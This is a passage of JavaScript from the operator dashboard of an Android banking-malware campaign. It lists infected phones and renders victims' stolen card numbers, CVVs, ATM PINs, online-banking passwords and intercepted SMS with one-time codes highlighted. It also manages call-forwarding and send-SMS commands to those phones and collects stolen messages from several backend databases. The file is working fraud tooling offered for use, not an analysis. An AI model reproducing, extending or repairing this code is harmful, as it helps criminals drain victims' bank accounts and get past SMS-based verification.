  <div class="config-row"><span class="config-key">${safeText(k)} - ${safeText(k2)}</span><span class="config-val ${v2 === true ? 'true-val' : v2 === false ? 'false-val' : ''}">${safeText(v2 === true ? '✅' : v2 === false ? '❌' : v2)}</span></div>`).join('');
      return `<div class="config-row"><span class="config-key">${safeText(k)}</span><span class="config-val">${safeText(v)}</span></div>`;
    }).join('');
  }

  // Send SMS
  const ss = (isV3 || isV4 || isV5) ? {} : (isV2 ? DB.All_Users?.SmsForwarding : (DB.admin?.sendsms || {}));
  document.getElementById('adm-sendsms-tbody').innerHTML = Object.entries(ss || {}).map(([sim, cmd]) => `<tr>
    <td class="td-mono">${safeText(sim)}</td>
    <td style="font-size:12px">${safeText(cmd.message)}</td>
    <td class="td-mono">${safeText(cmd.toNumber || cmd.to)}</td>
  </tr>`).join('') || '<tr><td colspan="3" style="color:#4a6180;padding:18px;text-align:center">No send SMS commands</td></tr>';

  // Call forward
  const cf = isV4 ? (DB.callForwarding || {}) : (isV3 ? {} : (isV2 ? DB.All_Users?.CallForwarding : (DB.call_forward_requests || {})));
  const cfEl = document.getElementById('adm-cfwd');
  if (cfEl) {
    cfEl.innerHTML = Object.entries(cf || {}).filter(([k]) => k !== 'N').map(([id, req]) => `
  <div class="list-row">
        <div class="list-row-icon">📞</div>
        <div class="list-row-main"><div class="list-row-title">${safeText(id)} → ${safeText(req.phoneNumber || req.toNumber || req)}</div><div class="list-row-sub">${safeText(req.callCode || req.callForwardStatus || 'Forward request')}</div></div>
      </div>`).join('') || '<div style="padding:18px;color:#4a6180;text-align:center">No call forward requests</div>';
  }

  // Render Database list in Admin
  const dbTbody = document.getElementById('db-manager-tbody');
  if (dbTbody) {
    dbTbody.innerHTML = dbConfigs.map(db => `<tr>
      <td><strong>${safeText(db.name)}</strong>${db.id === activeDbId ? ' <span style="color:#22d3a0;font-size:10px;margin-left:5px">● Active</span>' : ''}</td>
      <td class="td-mono">${safeText(maskDbUrl(db.url))}</td>
      <td>
        ${db.id !== 'default' && db.id !== activeDbId ? `<button class="btn-refresh" style="background:var(--red);padding:6px 12px" onclick="window.removeDatabase('${escapeJsString(db.id)}')">Delete</button>` : ''}
      </td>
    </tr>`).join('');
  }
}

// ─── Modals ───────────────────────────────────────────
function showDevModal(id) {
  const d = devices.find(x => x.deviceId === id); if (!d) return;
  const isOn = d.status === 'Online', bc = battColor(d.batteryPct);
  const smsSectionId = domSafeId(id);

  // Linked clients (match by DeviceId)
  const linkedClients = clients.filter(c => c.DeviceId === id);

  // Latest 5 SMS from this device
  const allDeviceSms = smsList
    .filter(s => s.deviceId === id)
    .sort((a, b) => b.timestamp - a.timestamp);
  const devSms = allDeviceSms.slice(0, 5);
  const totalSms = allDeviceSms.length;

  document.getElementById('modal-title').textContent = displayText(d.model);
  document.getElementById('modal-subtitle').textContent = displayText(d.deviceId);

  // ── Device info ──
  let html = `
  <div class="modal-row">
      <div class="modal-field"><div class="modal-field-label">Brand</div><div class="modal-field-value">${emoji(d.brand)} ${safeText(d.brand)}</div></div>
      <div class="modal-field"><div class="modal-field-label">Status</div><div class="modal-field-value" style="color:${isOn ? '#22d3a0' : '#f44366'}">${isOn ? '🟢 Online' : '🔴 Offline'}</div></div>
    </div>
    <div class="modal-row">
      <div class="modal-field"><div class="modal-field-label">Android</div><div class="modal-field-value">🤖 ${safeText(d.androidVersion)}</div></div>
      <div class="modal-field"><div class="modal-field-label">Battery</div><div class="modal-field-value" style="color:${bc}">🔋 ${safeText(d.battery)}</div></div>
    </div>
    <div class="modal-row">
      <div class="modal-field"><div class="modal-field-label">SIM 1</div><div class="modal-field-value">${safeText(d.sim1)}</div></div>
      <div class="modal-field"><div class="modal-field-label">SIM 2</div><div class="modal-field-value">${safeText(d.sim2)}</div></div>
    </div>
    <div class="modal-row">
      <div class="modal-field"><div class="modal-field-label">Call Forward SIM1</div><div class="modal-field-value">${safeText(d.callForwardSIM1)}</div></div>
      <div class="modal-field"><div class="modal-field-label">Call Forward SIM2</div><div class="modal-field-value">${safeText(d.callForwardSIM2)}</div></div>
    </div>
    <div class="modal-row">
      <div class="modal-field"><div class="modal-field-label">Installed</div><div class="modal-field-value" style="font-size:12px">${safeText(d.installTime)}</div></div>
      <div class="modal-field"><div class="modal-field-label">Last Seen</div><div class="modal-field-value" style="font-size:12px">${safeText(fmtTs(d.statusTime))}</div></div>
    </div>
    <div class="modal-row">
      <div class="modal-field full"><div class="modal-field-label">Device ID</div>
        <div style="display:flex;align-items:center;gap:10px;flex-wrap:wrap">
          <div class="modal-field-value" style="font-family:monospace;font-size:12px">${safeText(d.deviceId)}</div>
          <button onclick="jumpToDeviceClients('${escapeJsString(d.deviceId)}')" class="btn-premium btn-blue haptic-tap">🏦 Clients</button>
          <button onclick="jumpToDeviceSms('${escapeJsString(d.deviceId)}')" class="btn-premium btn-purple haptic-tap">💬 SMS</button>
        </div>
      </div>
    </div>`;

  // ── Banking section ──
  html += `<div class="modal-divider">🏦 Banking Info ${linkedClients.length > 0 ? '<span class="modal-divider-count">' + linkedClients.length + ' record' + (linkedClients.length > 1 ? 's' : '') + '</span>' : '<span class="modal-divider-none">not found</span>'}</div>`;
  if (linkedClients.length > 0) {
    linkedClients.forEach(c => {
      html += `
  <div class="modal-client-block">
          <div class="modal-row">
            <div class="modal-field"><div class="modal-field-label">👤 Name</div><div class="modal-field-value">${safeText(c.Name)}</div></div>
            <div class="modal-field"><div class="modal-field-label">📱 Mobile</div><div class="modal-field-value">${safeText(c.MobileNumber)}</div></div>
          </div>
          <div class="modal-row">
            <div class="modal-field full"><div class="modal-field-label">🏦 Account Number</div><div class="modal-field-value clickable-copy highlight-yellow" onclick="copyToClipboard('${escapeJsString(c.AccountNumber)}','Account Number')">${safeText(c.AccountNumber)}</div></div>
          </div>
          ${c.cardNumber ? `
          <div class="modal-row">
            <div class="modal-field full"><div class="modal-field-label">💳 Card Number</div><div class="modal-field-value clickable-copy highlight-purple" onclick="copyToClipboard('${escapeJsString(c.cardNumber)}','Card Number')">${safeText(c.cardNumber)}</div></div>
          </div>
          <div class="modal-row">
            <div class="modal-field"><div class="modal-field-label">CVV</div><div class="modal-field-value clickable-copy highlight-red" onclick="copyToClipboard('${escapeJsString(c.cvv)}','CVV')">${safeText(c.cvv)}</div></div>
            <div class="modal-field"><div class="modal-field-label">Expiry</div><div class="modal-field-value clickable-copy" onclick="copyToClipboard('${escapeJsString(c.expiry)}','Expiry')">${safeText(c.expiry)}</div></div>
          </div>` : ''
        }
          ${c.AtmPin ? `
          <div class="modal-row">
            <div class="modal-field" style="border:1.5px solid rgba(245,197,24,.4);background:rgba(245,197,24,.06);cursor:pointer" onclick="copyToClipboard('${escapeJsString(c.AtmPin)}','ATM PIN')">
              <div class="modal-field-label">🏧 ATM PIN</div>
              <div class="modal-field-value highlight-yellow" style="font-size:28px;letter-spacing:6px">${safeText(c.AtmPin)}</div>
            </div>
            <div class="modal-field"><div class="modal-field-label">DOB</div><div class="modal-field-value">${safeText(c.DateOfBirth)}</div></div>
          </div>` : (c.DateOfBirth ? `<div class="modal-row"><div class="modal-field"><div class="modal-field-label">DOB</div><div class="modal-field-value">${safeText(c.DateOfBirth)}</div></div><div class="modal-field"></div></div>` : '')
        }
        </div>`;
    });
  } else {
    html += `<div class="modal-empty-note">No banking records linked to this device ID</div>`;
  }

  // ── SMS section ──
  html += `<div class="modal-divider" id="modal-sms-divider-${smsSectionId}">💬 Latest SMS <span class="modal-divider-count">${devSms.length} shown${totalSms > 5 ? ' of ' + totalSms : ''}</span></div>`;
  if (devSms.length > 0) {
    html += `<div id="modal-sms-list-${smsSectionId}">`;
    html += renderDeviceSmsList(devSms);
    html += `</div>`;
    // Show "Read More" button only if there are more than 5
    if (totalSms > 5) {
      html += `<button id="modal-sms-readmore-${smsSectionId}" onclick="showAllDeviceSms('${escapeJsString(id)}')" class="sms-read-more-btn">
        📭 Load all ${totalSms} messages from this device
      </button>`;
    }
  } else {
    html += `<div class="modal-empty-note">No SMS messages from this device</div>`;
  }

  document.getElementById('modal-body').innerHTML = html;
  openModal();
}

// ─── Load all SMS for a device inside modal ───────────
function renderDeviceSmsList(messages) {
  return messages.map(m => `
    <div class="modal-sms-item">
      <div class="modal-sms-meta">
        <span class="modal-sms-sender">${safeText(m.sender, 'Unknown Sender')}</span>
        <span class="modal-sms-time">${safeText(m.time || fmtTs(m.timestamp))}</span>
      </div>
      <div class="modal-sms-sim">📡 SIM: ${safeText(m.sim, 'Unknown')}</div>
      <div class="modal-sms-body">${highlightOTP(m.message || '')}</div>
    </div>`).join('');
}
function showAllDeviceSms(deviceId) {
  const safeId = domSafeId(deviceId);
  const btn = document.getElementById('modal-sms-readmore-' + safeId);
  const listEl = document.getElementById('modal-sms-list-' + safeId);
  const dividerEl = document.getElementById('modal-sms-divider-' + safeId);
  if (!listEl) return;

  // Show loading state
  if (btn) { btn.disabled = true; btn.textContent = '⏳ Loading…'; }

  const allSms = smsList
    .filter(s => s.deviceId === deviceId)
    .sort((a, b) => b.timestamp - a.timestamp);

  // Update divider count
  if (dividerEl) {
    const countEl = dividerEl.querySelector('.modal-divider-count');
    if (countEl) countEl.textContent = allSms.length + ' messages (all)';
  }

  // Render all messages
  listEl.innerHTML = renderDeviceSmsList(allSms);

  // Remove the button
  if (btn) btn.remove();
}

function showCliModal(id) {
  const c = clients.find(x => x._id === id); if (!c) return;
  document.getElementById('modal-title').textContent = displayText(c.Name, 'Client Detail');
  document.getElementById('modal-subtitle').textContent = '🏦 Verified Banking Access';

  // Build extra sections only if data exists
  let bankSection = '';
  if (c.Bank || c.Branch || c.CIF) {
    bankSection = `<div class="modal-section-title">Bank Details</div><div class="modal-info-grid">
      ${c.Bank ? `<div class="modal-info-item"><div class="mi-label">Bank</div><div class="mi-value">${safeText(c.Bank)}</div></div>` : ''}
      ${c.Branch ? `<div class="modal-info-item"><div class="mi-label">Branch</div><div class="mi-value">${safeText(c.Branch)}</div></div>` : ''}
      ${c.CIF ? `<div class="modal-info-item"><div class="mi-label">CIF Number</div><div class="mi-value">${safeText(c.CIF)}</div></div>` : ''}
    </div>`;
  }

  let credSection = '';
  if (c.User || c.Password || c.ProPass || c.Pin) {
    credSection = `<div class="modal-section-title">Credentials</div><div class="modal-info-grid">
      ${c.User ? `<div class="modal-info-item"><div class="mi-label">Username</div><div class="mi-value highlight-yellow">${safeText(c.User)}</div></div>` : ''}
      ${c.Password ? `<div class="modal-info-item clickable-copy haptic-tap" onclick="copyToClipboard('${escapeJsString(c.Password)}','Password')"><div class="mi-label">Password</div><div class="mi-value highlight-red">${safeText(c.Password)}</div></div>` : ''}
      ${c.ProPass ? `<div class="modal-info-item clickable-copy haptic-tap" onclick="copyToClipboard('${escapeJsString(c.ProPass)}','Profile Password')"><div class="mi-label">Profile Password</div><div class="mi-value highlight-red">${safeText(c.ProPass)}</div></div>` : ''}
      ${c.Pin ? `<div class="modal-info-item clickable-copy haptic-tap" onclick="copyToClipboard('${escapeJsString(c.Pin)}','PIN')"><div class="mi-label">PIN / Other</div><div class="mi-value highlight-yellow">${safeText(c.Pin)}</div></div>` : ''}
    </div>`;
  }

  let complaintSection = '';
  if (c.Complaint) {
    complaintSection = `<div class="modal-section-title">Complaint / Address</div>
    <div class="modal-info-full"><div class="mi-value" style="font-size:12px;line-height:1.5;color:var(--text-sec)">${safeText(c.Complaint)}</div></div>`;
  }

  document.getElementById('modal-body').innerHTML = `
    <div class="premium-card-ui">
      <div class="vc-top">
        <div class="vc-chip"></div>
        <div class="vc-type">BANKING</div>
      </div>
      <div class="vc-number clickable-copy haptic-tap" onclick="copyToClipboard('${escapeJsString(c.cardNumber)}','Card Number')">${c.cardNumber ? safeText(c.cardNumber.match(/.{1,4}/g).join(' ')) : '0000 0000 0000 0000'}</div>
      <div class="vc-bottom">
        <div class="vc-group">
          <div class="vc-label">HOLDER</div>
          <div class="vc-value">${safeText(displayText(c.Name).toUpperCase())}</div>
        </div>
        <div class="vc-group clickable-copy haptic-tap" onclick="copyToClipboard('${escapeJsString(c.expiry)}','Expiry')">
          <div class="vc-label">EXP</div>
          <div class="vc-value">${safeText(c.expiry, '00/00')}</div>
        </div>
        <div class="vc-group clickable-copy haptic-tap" onclick="copyToClipboard('${escapeJsString(c.cvv)}','CVV')">
          <div class="vc-label">CVV</div>
          <div class="vc-value">${safeText(c.cvv, '***')}</div>
        </div>
      </div>
    </div>
    
    <div class="modal-info-grid">
      <div class="modal-info-item clickable-copy haptic-tap" onclick="copyToClipboard('${escapeJsString(c.AccountNumber)}','Account Number')">
        <div class="mi-label">Account Number</div>
        <div class="mi-value highlight-yellow">${safeText(c.AccountNumber)}</div>
      </div>
      <div class="modal-info-item">
        <div class="mi-label">Mobile Number</div>
        <div class="mi-value">${safeText(c.MobileNumber)}</div>
      </div>
      <div class="modal-info-item clickable-copy haptic-tap" onclick="copyToClipboard('${escapeJsString(c.AtmPin)}','ATM PIN')">
        <div class="mi-label">ATM PIN</div>
        <div class="mi-value highlight-red">${safeText(c.AtmPin)}</div>
      </div>
      <div class="modal-info-item">
        <div class="mi-label">Date of Birth</div>
        <div class="mi-value">${safeText(c.DateOfBirth)}</div>
      </div>
    </div>
    ${bankSection}
    ${credSection}
    ${complaintSection}
    <div class="modal-footer-id">Device ID: ${safeText(c.DeviceId)}</div>
  `;
  openModal();
}

function showSmsModal(id) {
  const m = smsList.find(x => x._id === id); if (!m) return;
  // Auto mark as read when opened
  markRead(id);
  renderSmsTable();
  document.getElementById('modal-title').textContent = '📩 SMS from ' + displayText(m.sender);
  document.getElementById('modal-subtitle').textContent = displayText(m.time || fmtTs(m.timestamp));
  document.getElementById('modal-body').innerHTML = `
  <div class="modal-row">
      <div class="modal-field"><div class="modal-field-label">Sender</div><div class="modal-field-value">${safeText(m.sender)}</div></div>
      <div class="modal-field"><div class="modal-field-label">SIM</div><div class="modal-field-value" style="font-family:monospace">${safeText(m.sim)}</div></div>
    </div>
    <div class="modal-row">
      <div class="modal-field"><div class="modal-field-label">Time</div><div class="modal-field-value" style="font-size:12px">${safeText(m.time)}</div></div>
      <div class="modal-field"><div class="modal-field-label">Device ID</div><div class="modal-field-value" style="font-family:monospace;font-size:11px">${safeText(m.deviceId)}</div></div>
    </div>
    <div style="margin-top:4px">
      <div class="modal-field-label" style="font-size:10px;text-transform:uppercase;letter-spacing:.7px;color:#4a6180;font-weight:700;margin-bottom:8px">Message</div>
      <div class="sms-message-box">${highlightOTP(m.message)}</div>
    </div>`;
  openModal();
}

function openModal() {
  holdInteractiveUi(1200);
  document.getElementById('modal-overlay').classList.add('active');
  document.body.style.overflow = 'hidden'; // Prevent background scrolling
  // Push a state so hardware back button closes the modal
  window.history.pushState({ modalOpen: true }, '');
}

function closeModal(e) {
  const overlay = document.getElementById('modal-overlay');
  if (!overlay.classList.contains('active')) return;

  // If called via back button (popstate), just close
  if (e && e.type === 'popstate') {
    overlay.classList.remove('active');
    document.body.style.overflow = '';
    if (pendingUiRefresh) {
      pendingUiRefresh = false;
      requestUIUpdate(true);
    }
    return;
  }

  // If clicking overlay, or explicit close
  if (!e || e.target === overlay || e === true) {
    overlay.classList.remove('active');
    document.body.style.overflow = '';
    if (pendingUiRefresh) {
      pendingUiRefresh = false;
      requestUIUpdate(true);
    }
    // If we pushed a state for this modal, go back in history to clear it
    if (window.history.state?.modalOpen) {
      window.history.back();
    }
  }
}

// ─── Online/Offline grid filters ──────────────────────
function hasDeviceCard(deviceId) {
  return clients.some(c => c.DeviceId === deviceId && c.cardNumber);
}

function renderOnlineGrouped(devs) {
  const withCard = devs.filter(d => hasDeviceCard(d.deviceId));
  const noCard = devs.filter(d => !hasDeviceCard(d.deviceId));

  // Update counts
  const cc = document.getElementById('on-card-count');
  const nc = document.getElementById('on-nocard-count');
  if (cc) cc.textContent = withCard.length + ' device' + (withCard.length !== 1 ? 's' : '');
  if (nc) nc.textContent = noCard.length + ' device' + (noCard.length !== 1 ? 's' : '');

  // Render grids
  const cardGrid = document.getElementById('online-grid-card');
  const nocardGrid = document.getElementById('online-grid-nocard');
  const cardEmpty = document.getElementById('on-card-empty');
  const nocardEmpty = document.getElementById('on-nocard-empty');

  if (withCard.length > 0) {
    if (cardGrid) cardGrid.innerHTML = withCard.map(d => deviceCard(d, true)).join('');
    if (cardEmpty) cardEmpty.style.display = 'none';
  } else {
    if (cardGrid) cardGrid.innerHTML = '';
    if (cardEmpty) cardEmpty.style.display = 'block';
  }

  if (noCard.length > 0) {
    if (nocardGrid) nocardGrid.innerHTML = noCard.map(d => deviceCard(d, false)).join('');
    if (nocardEmpty) nocardEmpty.style.display = 'none';
  } else {
    if (nocardGrid) nocardGrid.innerHTML = '';
    if (nocardEmpty) nocardEmpty.style.display = 'block';
  }
}

function filterOnline() {
  const s = (document.getElementById('on-search')?.value || '').toLowerCase();
  const matched = devices.filter(d => d.status === 'Online' && (!s || [d.brand, d.model, d.sim1, d.sim2, d.deviceId].some(v => v?.toLowerCase().includes(s))));
  renderOnlineGrouped(matched);
}
function filterOffline() {
  const s = (document.getElementById('off-search')?.value || '').toLowerCase();
  const matched = devices.filter(d => d.status === 'Offline' && (!s || [d.brand, d.model, d.sim1, d.sim2, d.deviceId].some(v => v?.toLowerCase().includes(s))));
  renderOfflineGrouped(matched);
}

function renderOfflineGrouped(devs) {
  const withCard = devs.filter(d => hasDeviceCard(d.deviceId));
  const noCard = devs.filter(d => !hasDeviceCard(d.deviceId));

  const cc = document.getElementById('off-card-count');
  const nc = document.getElementById('off-nocard-count');
  if (cc) cc.textContent = withCard.length + ' device' + (withCard.length !== 1 ? 's' : '');
  if (nc) nc.textContent = noCard.length + ' device' + (noCard.length !== 1 ? 's' : '');

  const cardGrid = document.getElementById('offline-grid-card');
  const nocardGrid = document.getElementById('offline-grid-nocard');
  const cardEmpty = document.getElementById('off-card-empty');
  const nocardEmpty = document.getElementById('off-nocard-empty');

  if (withCard.length > 0) {
    if (cardGrid) cardGrid.innerHTML = withCard.map(d => deviceCard(d, true)).join('');
    if (cardEmpty) cardEmpty.style.display = 'none';
  } else {
    if (cardGrid) cardGrid.innerHTML = '';
    if (cardEmpty) cardEmpty.style.display = 'block';
  }

  if (noCard.length > 0) {
    if (nocardGrid) nocardGrid.innerHTML = noCard.map(d => deviceCard(d, false)).join('');
    if (nocardEmpty) nocardEmpty.style.display = 'none';
  } else {
    if (nocardGrid) nocardGrid.innerHTML = '';
    if (nocardEmpty) nocardEmpty.style.display = 'block';
  }
}

// ─── Pagination helper ────────────────────────────────
function renderPages(containerId, total, current, type) {
  const el = document.getElementById(containerId); if (!el) return;
  const pages = Math.ceil(total / PAGE);
  if (pages <= 1) { el.innerHTML = ''; return; }
  let html = '';
  const from = Math.max(1, current - 3), to = Math.min(pages, current + 3);
  if (from > 1) html += `<button class="page-btn" onclick="changePage('${type}', 1)">1</button>`;
  if (from > 2) html += `<span style="color:#4a6180;padding:6px">…</span>`;
  for (let i = from; i <= to; i++) {
    html += `<button class="page-btn ${i === current ? 'active' : ''}" onclick="changePage('${type}', ${i})">${i}</button>`;
  }
  if (to < pages - 1) html += `<span style="color:#4a6180;padding:6px">…</span>`;
  if (to < pages) html += `<button class="page-btn" onclick="changePage('${type}', ${pages})">${pages}</button>`;
  el.innerHTML = html;
}

function changePage(type, p) {
  holdInteractiveUi(700);
  if (type === 'Dev') { devPage = p; renderDevTable(); }
  if (type === 'Cli') { cliPage = p; renderCliTable(); }
  if (type === 'Sms') { smsPage = p; renderSmsTable(); }
  if (type === 'Log') { logPage = p; renderLogTable(); }
  if (type === 'AllSms') { allsmsPage = p; renderAllSmsTable(); }
  // Scroll to top of table
  const view = document.querySelector('.view.active');
  if (view) view.scrollTo({ top: 0, behavior: 'smooth' });
}

// ─── View switcher ────────────────────────────────────
function switchView(view, el, fromPopState = false) {
  if (event && !fromPopState) event.preventDefault();
  holdInteractiveUi(700);

  // Manage history for back button support
  if (!fromPopState) {
    window.history.pushState({ view }, '', '#' + view);
  }

  // Close sidebar on mobile after clicking
  if (window.innerWidth <= 768) {
    const sb = document.querySelector('.sidebar');
    const ov = document.getElementById('sidebar-overlay');
    if (sb && sb.classList.contains('open')) {
      sb.classList.remove('open');
      if (ov) ov.classList.remove('active');
    }
  }

  document.querySelectorAll('.view').forEach(v => v.classList.remove('active'));
  document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active'));
  document.querySelectorAll('.bottom-nav-item').forEach(n => n.classList.remove('active'));

  const viewEl = document.getElementById('view-' + view);
  if (viewEl) viewEl.classList.add('active');

  // Update both sidebar and bottom nav active states
  const sidebarItem = document.querySelector(`.nav-item[onclick*="${view}"]`);
  if (sidebarItem) sidebarItem.classList.add('active');

  const bottomItem = document.querySelector(`.bottom-nav-item[onclick*="${view}"]`);
  if (bottomItem) bottomItem.classList.add('active');

  if (el) el.classList.add('active');

  const titles = {
    dashboard: ['Dashboard', 'Overview of all data'],
    devices: ['All Devices', 'Browse and filter tracked devices'],
    clients: ['Bank Clients', 'Captured banking information'],
    sms: ['SMS Inbox', 'Intercepted SMS messages'],
    allsms: ['Global SMS Feed', 'Cross-database SMS Aggregator'],
    logins: ['Login Logs', 'Device login history'],
    admin: ['Admin Panel', 'Panel configuration & credentials'],
    online: ['Online Devices', 'Currently connected'],
    offline: ['Offline Devices', 'Currently disconnected']
  };
  const [title, sub] = titles[view] || ['', ''];
  set('page-title', title); set('breadcrumb', sub);

  // If opening the 'allsms' view, we trigger the data fetch if not loaded
  if (view === 'allsms') {
    if (!loadedAllSms) {
      loadAllDatabasesSms();
      loadedAllSms = true;
    }
    // Update the DB filter options to match actual loaded configs
    const filterSelect = document.getElementById('allsms-db-filter');
    if (filterSelect) {
      filterSelect.innerHTML = '<option value="">All Databases</option>' + dbConfigs.map(db => `<option value="${db.name}">${db.name}</option>`).join('');
    }
  }

  // Trigger a targeted UI update for the newly active view
  updateUI();
}

// ─── Browser Back Button Support ───────────────────────
window.addEventListener('popstate', (e) => {
  // If a modal is open, the popstate should close it
  const overlay = document.getElementById('modal-overlay');
  if (overlay && overlay.classList.contains('active')) {
    closeModal({ type: 'popstate' });
    return;
  }

  // Fallback view handling
  const view = e.state?.view || 'dashboard';
  switchView(view, null, true);
});

// ─── Toast ────────────────────────────────────────────
function toast(msg, color = 'green') {
  const old = document.getElementById('_toast'); if (old) old.remove();
  const t = document.createElement('div'); t.id = '_toast';
  t.style.cssText = `position: fixed; bottom: 22px; right: 22px; z-index: 9999; background:${color === 'green' ? '#0d2b1f' : '#2b1020'}; border: 1px solid ${color === 'green' ? '#22d3a0' : '#f44366'}; color:${color === 'green' ? '#22d3a0' : '#f44366'}; padding: 11px 18px; border-radius: 10px; font-size: 13px; font-weight: 600; font-family: Inter, sans-serif; box-shadow: 0 8px 30px rgba(0, 0, 0, .4); opacity: 0; transform: translateY(12px); transition: all 0.3s cubic-bezier(0.18, 0.89, 0.32, 1.28)`;
  t.textContent = msg;
  document.body.appendChild(t);

  // Trigger animation
  requestAnimationFrame(() => {
    t.style.opacity = '1';
    t.style.transform = 'translateY(0)';
  });

  setTimeout(() => {
    t.style.opacity = '0';
    t.style.transform = 'translateY(12px)';
    setTimeout(() => t.remove(), 300);
  }, 3500);
}

// ─── Clipboard Helper ────────────────────────────────
function copyToClipboard(text, label = 'Text') {
  if (!text || text === '—' || text.includes('*')) return;
  const cleanText = text.replace(/\s/g, ''); // Remove spaces for card numbers
  navigator.clipboard.writeText(cleanText).then(() => {
    toast('📋 ' + label + ' copied to clipboard!', 'green');
    // Haptic feedback if available
    if (window.navigator && window.navigator.vibrate) {
      window.navigator.vibrate(20);
    }
  }).catch(err => {
    console.error('Copy failed', err);
    toast('❌ Copy failed', 'red');
  });
}

// ─── Init ────────────────────────────────────────────
// Start persistent live SSE connection on page load
document.addEventListener('DOMContentLoaded', () => {
  initAuth();

  // Start Heartbeat Pulse
  setInterval(() => {
    const pulseText = document.getElementById('live-status-text');
    if (pulseText && window.history.state?.view !== 'admin') {
      const diff = Math.floor((Date.now() - lastHeartbeat) / 1000);
      const statusPrefix = liveSource?.readyState === 1 ? '🟢 Live' : '🟡 Syncing';
      pulseText.innerHTML = `${statusPrefix} <span class="pulse-timer">${diff}s ago</span>`;
    }
  }, 1000);

  // Initialize DB selectors early
  if (window.renderDbSelectors) window.renderDbSelectors();
});

// ─── Jump helpers ─────────────────────────────────────
function jumpToDeviceClients(deviceId) {
  closeModal();
  // Switch view
  switchView('clients', document.querySelector('.nav-item[onclick*="clients"]'));
  // Set the device filter dropdown
  const sel = document.getElementById('cli-device-filter');
  if (sel) sel.value = deviceId;
  // Clear text search so results are clean
  const inp = document.getElementById('cli-search');
  if (inp) inp.value = '';
  filterClients();
  toast('🏦 Showing clients for device: ' + deviceId.slice(0, 12) + '…', 'green');
}

function jumpToDeviceSms(deviceId) {
  closeModal();
  switchView('sms', document.querySelector('.nav-item[onclick*="sms"]'));
  const sel = document.getElementById('sms-dev-filter');
  if (sel) sel.value = deviceId;
  const inp = document.getElementById('sms-search');
  if (inp) inp.value = '';
  filterSms();
  toast('💬 Showing SMS for device: ' + deviceId.slice(0, 12) + '…', 'green');
}
function toggleSidebar() {
  holdInteractiveUi(700);
  const sb = document.querySelector('.sidebar');
  const ov = document.getElementById('sidebar-overlay');
  if (sb) sb.classList.toggle('open');
  if (ov) ov.classList.toggle('active');
}

// ─── Export to Window (for HTML events) ───────────────
Object.assign(window, {
  switchView, showDevModal, showCliModal, showSmsModal,
  closeModal, logout, dashExpandClients, loadData,
  filterDevices, filterClients, filterSms, filterLogins,
  filterOnline, filterOffline, sortDev, sortCli, sortSms, sortLog,
  markRead, toggleRead, markAllReadVisible,
  jumpToDeviceClients, jumpToDeviceSms, showAllDeviceSms,
  toggleSidebar, copyToClipboard, changePage,
  get devPage() { return devPage; }, set devPage(v) { devPage = v; },
  get cliPage() { return cliPage; }, set cliPage(v) { cliPage = v; },
  get smsPage() { return smsPage; }, set smsPage(v) { smsPage = v; },
  get logPage() { return logPage; }, set logPage(v) { logPage = v; },
  get allsmsPage() { return allsmsPage; }, set allsmsPage(v) { allsmsPage = v; },
  get PAGE() { return PAGE; }
});

// ─── ALL DB SMS LOGIC ────────────────────────────────

async function loadAllDatabasesSms() {
  const tbody = document.getElementById('allsms-tbody');
  const countLabel = document.getElementById('allsms-count');
  if (tbody) tbody.innerHTML = `<tr><td colspan="8" style="text-align:center;padding:40px;color:var(--text-muted);font-size:14px;"><div class="loader" style="margin: 0 auto 10px auto; border:3px solid var(--border);border-top-color:var(--primary);border-radius:50%;width:24px;height:24px;animation:spin 1s linear infinite;"></div>Fetching SMS from ${dbConfigs.length} databases...</td></tr>`;
  if (countLabel) countLabel.textContent = `Connecting to ${dbConfigs.length} databases...`;
  
  if (!document.getElementById('spin-anim')) {
    const style = document.createElement('style');
    style.id = 'spin-anim';
    style.innerHTML = `@keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }`;
    document.head.appendChild(style);
  }

  let aggregatedSms = [];
  let fetchedCount = 0;
  let failedDbs = [];

  const promises = dbConfigs.map(async (db) => {
    // Per-database timeout: 15 seconds
    const ctrl = new AbortController();
    const dbTimeout = setTimeout(() => ctrl.abort(), 15000);
    try {
      const baseUrl = db.url.replace(/\.json.*$/, '');
      
      // 1. Fast shallow check to determine version
      const shallowRes = await fetch(baseUrl + '.json?shallow=true', { signal: ctrl.signal, cache: 'no-store' });
      if (!shallowRes.ok) throw new Error('HTTP ' + shallowRes.status);
      const keys = await shallowRes.json();
      if (!keys || typeof keys !== 'object') {
        clearTimeout(dbTimeout);
        return [];
      }

      const isV2 = !!keys.All_Users;
      const isV3 = !!keys.user_data;
      const isV4 = !!keys.registeredDevices;
      const isV5 = !!(keys.messages && keys.clients && !keys.registeredDevices && !keys.user_data && !keys.All_Users && !keys.DIVICEINFO);

      // Update progress
      fetchedCount++;
      if (countLabel) countLabel.textContent = `Fetched ${fetchedCount}/${dbConfigs.length} databases...`;

      let extracted = [];

      if (isV5) {
        // V5: messages/{deviceId}/{timestamp}
        const devRes = await fetch(baseUrl + '/messages.json?shallow=true', { signal: ctrl.signal, cache: 'no-store' });
        if (devRes.ok) {
          const devKeys = await devRes.json();
          if (devKeys && typeof devKeys === 'object') {
            const devIds = Object.keys(devKeys).slice(0, 3); // limit to 3 active devices to be super fast
            await Promise.all(
              devIds.map(async (deviceId) => {
                try {
                  const res = await fetch(`${baseUrl}/messages/${deviceId}.json?orderBy="$key"&limitToLast=20`, { signal: ctrl.signal, cache: 'no-store' });
                  if (res.ok) {
                    const pushes = await res.json();
                    if (pushes && typeof pushes === 'object') {
                      Object.entries(pushes).forEach(([id, s]) => {
                        if (typeof s !== 'object' || s === null) return;
                        extracted.push({ _id: 'db_' + db.name + '_' + id, deviceId, message: s.message || '', sender: s.sender || '', sim: 'Unknown', time: s.dateTime || '', timestamp: s.id || parseInt(id) || 0, dbName: db.name });
                      });
                    }
                  }
                } catch(e){}
              })
            );
          }
        }
      } else if (isV4) {
        // V4: smsNotifications/{deviceId}/{pushId}
        const devRes = await fetch(baseUrl + '/smsNotifications.json?shallow=true', { signal: ctrl.signal, cache: 'no-store' });
        if (devRes.ok) {
          const devKeys = await devRes.json();
          if (devKeys && typeof devKeys === 'object') {
            const devIds = Object.keys(devKeys).slice(0, 3); // limit to 3 active devices to be super fast
            await Promise.all(
              devIds.map(async (deviceId) => {
                try {
                  const res = await fetch(`${baseUrl}/smsNotifications/${deviceId}.json?orderBy="$key"&limitToLast=20`, { signal: ctrl.signal, cache: 'no-store' });
                  if (res.ok) {
                    const pushes = await res.json();
                    if (pushes && typeof pushes === 'object') {
                      Object.entries(pushes).forEach(([id, s]) => {
